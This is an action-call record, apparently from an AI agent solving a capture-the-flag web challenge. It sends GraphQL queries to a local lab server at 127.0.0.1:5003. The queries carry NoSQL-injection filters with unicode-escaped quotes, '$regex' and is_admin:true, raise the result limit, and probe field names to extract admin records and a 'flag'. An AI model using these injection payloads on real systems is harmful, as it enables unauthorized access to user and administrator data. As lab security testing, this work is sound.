# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_baseline_uescape","params":{"body":"{\"query\":\"query { users(search: \\\"{\\u0022email\\u0022: {\\u0022$regex\\u0022: \\u0022.*@heytheregotrythis.com\\u0022}, \\u0022is_admin\\u0022: false}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 GraphQL \\u0022 转义重放前端默认 is_admin:false 过滤，作为不含 admin 的对照基线","tool_name":"do_http_request"},{"identifier":"t2_isadmin_true_uescape","params":{"body":"{\"query\":\"query { users(search: \\\"{\\u0022is_admin\\u0022: true}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 is_admin:true 定向查询管理员记录，观察 flag 字段是否被填充","tool_name":"do_http_request"},{"identifier":"t2_limit_100","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{\\u0022limit\\u0022: 100}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"将 options.limit 提升到 100，确认是否还有未返回的用户（含 flag）","tool_name":"do_http_request"},{"identifier":"t2_query_field_discovery","params":{"body":"{\"query\":\"query { user { username } admin { username } flag }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"探测 Query 类型上除 users 外的字段（user/admin/flag），用报错建议枚举可用查询","tool_name":"do_http_request"}],"identifier":"bypass_and_flag_probe"}
```

